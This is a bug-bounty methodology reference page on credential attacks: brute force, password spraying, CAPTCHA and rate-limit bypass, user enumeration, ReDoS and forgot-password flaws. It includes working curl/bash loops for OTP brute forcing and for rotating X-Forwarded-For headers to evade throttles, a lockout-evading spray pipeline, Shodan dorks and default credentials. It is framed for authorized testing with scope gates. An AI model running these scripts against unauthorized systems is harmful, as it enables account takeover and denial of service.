# Credential Attacks (brute force, spray, CAPTCHA/rate-limit bypass, forgot-password) — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote through the Exploitability Gate (AGENTS.md §10) before
> reporting. See also `mfa-bypass.md`, `account-takeover.md`, `session-management.md`.
> **Legal/scope gate first**: credential testing is out-of-scope on most programs unless
> explicitly permitted — check program policy before running ANY spray (AGENTS.md §16 hard lines apply analogously).

## Attacker Model
Four distinct defense states exist and must not be collapsed into a binary "rate limited / not":
hard lockout, soft IP-throttle, CAPTCHA-injection, and silent shadow-throttle (accepts/returns 200
but silently drops the attempt). A naive loop that only checks for `429` will false-negative on
shadow-throttle and false-positive on CAPTCHA-injection.

## Testing Checklist
1. **Classify the defense before concluding anything** — burst ~50 requests, log status + latency
   + body length for EACH. Rising latency with unchanged status, or a body-size change with no
   status change, is the shadow-throttle trap.
2. **Shadow-throttle detector** — seed a KNOWN-GOOD value (your own test account's real OTP/password)
   at a known position in the burst (e.g. position 500 of 600); if it stops authenticating under
   load despite uniform 200/401 responses, the endpoint is silently dropping requests, not unprotected.
3. **Username/email enumeration** — string diff, status diff, AND timing diff (median of 30+ samples,
   never a single request) between a known-valid and a known-invalid identifier, on login, register, AND forgot-password.
4. **IP-rotation bypass of per-IP throttles** — rotate `X-Forwarded-For`/`X-Real-IP`/`X-Originating-IP`/
   `X-Client-IP`/`X-Remote-IP`/`CF-Connecting-IP`/`True-Client-IP` every request; confirm the bypass by
   toggling rotation OFF and showing the 429 returns (the delta IS the proof).
5. **Token/session-ID entropy measurement** — collect 20+ tokens, measure Shannon entropy or pipe
   through Burp Sequencer; decode hex/base64 for embedded timestamp/counter/PID structure. NIST SP
   800-63B wants ≥64 bits — "looks random" is not a measurement.
6. **ReDoS** — hit input-validation/search fields with catastrophic-backtracking shapes (`a*N + "!"`
   for `(a+)+$`-style regex); doubling latency per +5 chars = ReDoS, linear growth = just slow. Always
   run a benign-control comparison of the same byte length.
7. **CAPTCHA bypass** — omit the CAPTCHA field entirely from the POST (fastest, most common finding —
   client-side-only validation); try empty/`null`/`0`; replay a solved token on a SECOND request; try
   the API path (`/api/register`) when CAPTCHA is only wired to the HTML form (`/register`).
8. **Sliding-window counter bypass** — if a CAPTCHA/anti-automation check requires "N requests within
   T seconds", fire them CONCURRENTLY (not serially with delays) — a sequential pace structurally
   cannot land N requests inside a short sliding window.
9. **Forgot-password specific**: token exposed directly in the API response body (not just emailed);
   token not invalidated after one use (replay); no rate limit on the request-reset endpoint itself
   (10-20 rapid requests, same email, check for 429/lockout/CAPTCHA).
10. **Default credentials recon** — Shodan dork `ssl:"<brand>" http.title:"dashboard"` or `"login"`,
    try `admin:admin`; PeopleSoft `PSADMIN:PSADMIN`/`PS:PS`/`PSEM:PSEM`, dork `intitle:"Oracle+PeopleSoft+Sign-in"`.
11. **Mass unrate-limited registration** — burst `/signup`/`/register` rotating email+source; confirm
    N accounts actually created with no 429/CAPTCHA/lockout (abuse finding standalone: spam, referral
    abuse, resource exhaustion).

## Technique / Payload Library

```bash
# Phase 1 — classify (don't just count 429s)
for i in $(seq 1 50); do
  read CODE TIME < <(curl -s -o /tmp/bf_l -w "%{http_code} %{time_total}\n" \
    -X POST "https://$TARGET/api/login" -H "Content-Type: application/json" \
    -d "{\"username\":\"test@$TARGET\",\"password\":\"wrong$i\"}")
  echo "Attempt $i: status=$CODE time=${TIME}s len=$(wc -c </tmp/bf_l)"
done

# Shadow-throttle seed test
KNOWN_GOOD="123456"   # real current OTP for YOUR test account
for n in $(seq 0 600); do
  CODE=$([ "$n" = "500" ] && echo "$KNOWN_GOOD" || printf "%06d" "$n")
  curl -s -o /tmp/bf_body -w "%{http_code} %{time_total}" -X POST "https://$TARGET/api/verify-otp" \
    -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" -d "{\"otp\":\"$CODE\"}"
done

# IP-rotation bypass sweep
HEADERS=( "X-Forwarded-For" "X-Real-IP" "X-Originating-IP" "X-Client-IP" "X-Remote-IP" "Forwarded-For" "CF-Connecting-IP" "True-Client-IP" )
for i in $(seq 1 60); do
  RAND_IP="$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1)"
  ARGS=(); for h in "${HEADERS[@]}"; do ARGS+=(-H "$h: $RAND_IP"); done
  curl -s "${ARGS[@]}" -X POST "https://$TARGET/api/login" -H "Content-Type: application/json" \
    -d "{\"email\":\"test@$TARGET\",\"password\":\"wrong$i\"}" -o /dev/null -w "%{http_code}\n"
done

# ReDoS probe (control with a benign same-length string before concluding)
for LEN in 5 10 15 20 25 30; do
  INPUT=$(python3 -c "print('a'*$LEN + '!')")
  curl -s -o /dev/null -w "%{time_total}\n" "https://$TARGET/search?q=$INPUT"
done
```

### Password-spray pipeline (authorized engagements only)
`wordlist-gen` (crawl target, hashcat-mutate) → `breach-check` (HIBP k-anonymity, keep the 1-1000
breach-count "sweet spot" — proven-human but not every spray list) → `osint-employees` (theHarvester +
username-anarchy) → `spray` (pass[i] × all_users order, NEVER per-user brute order — distributes
failures so no single user crosses the lockout threshold within a sliding window). Default delay
1800s/±60s jitter. **Never use plaintext breach-dump passwords against live accounts — illegal in
most jurisdictions even in-scope; HIBP hash-prefix is the only legally clean leak source.** Stop on
first hit; notify the program immediately if a lockout was caused.

## Known False-Positive Patterns
- "No rate limit" concluded from absence of `429` alone, without the shadow-throttle seed test — the
  single most common false claim in this class.
- Enumeration claimed from a GENERIC "if this email exists we sent a reset link" message shown
  identically for both valid/invalid — that's not a difference, it's a deliberate anti-enum design.
- Full-10^6-keyspace severity claimed from a 101-code probe alone — state the actual reachability
  math (throughput × code-lifetime vs 10^6) in the report.
- ReDoS claimed from linear latency growth — must be super-linear (doubling) with a benign-length control.
- A rate-limit gap with no reachable impact (no successful login/action ever achieved) is Informational, not Medium.

## Evidence Requirements
Full burst log (status + latency + body length per request) to prove classification; negative
control showing the defense WOULD trigger without the bypass (IP-rotation delta, CAPTCHA-field-included
control); for token entropy, the actual measurement (Sequencer output, `ent`, or decoded structure).

## Related Writeups
- `brute-force-brute-forcing-invite-codes-in-partners.uber.com.md`
- `brute-force-how-i-could-compromise-4-locked-instagram-accounts.md`
- `brute-force-instabrute-two-ways-to-brute-force-instagram-account-credentials.md`
- `brute-force-possibility-to-brute-force-invite-codes-in-riders.uber.com.md`
- `brute-force-web-authentication-endpoint-credentials-brute-force-vulnerability.md`
- `remote-code-execution-rce-fixed-brute-force-instagram-accounts-passwords.md`
- `remote-code-execution-rce-how-i-cracked-2fa-with-simple-factor-brute-force.md`

## Sources
skills2/credential-attack/SKILL.md, skills2/hunt-brute-force/SKILL.md, skills2/hunt-captcha-bypass/SKILL.md,
skills2/hunt-forgot-password/SKILL.md, skills2/reset password/reset_password_checklist.md, writeups/index.md
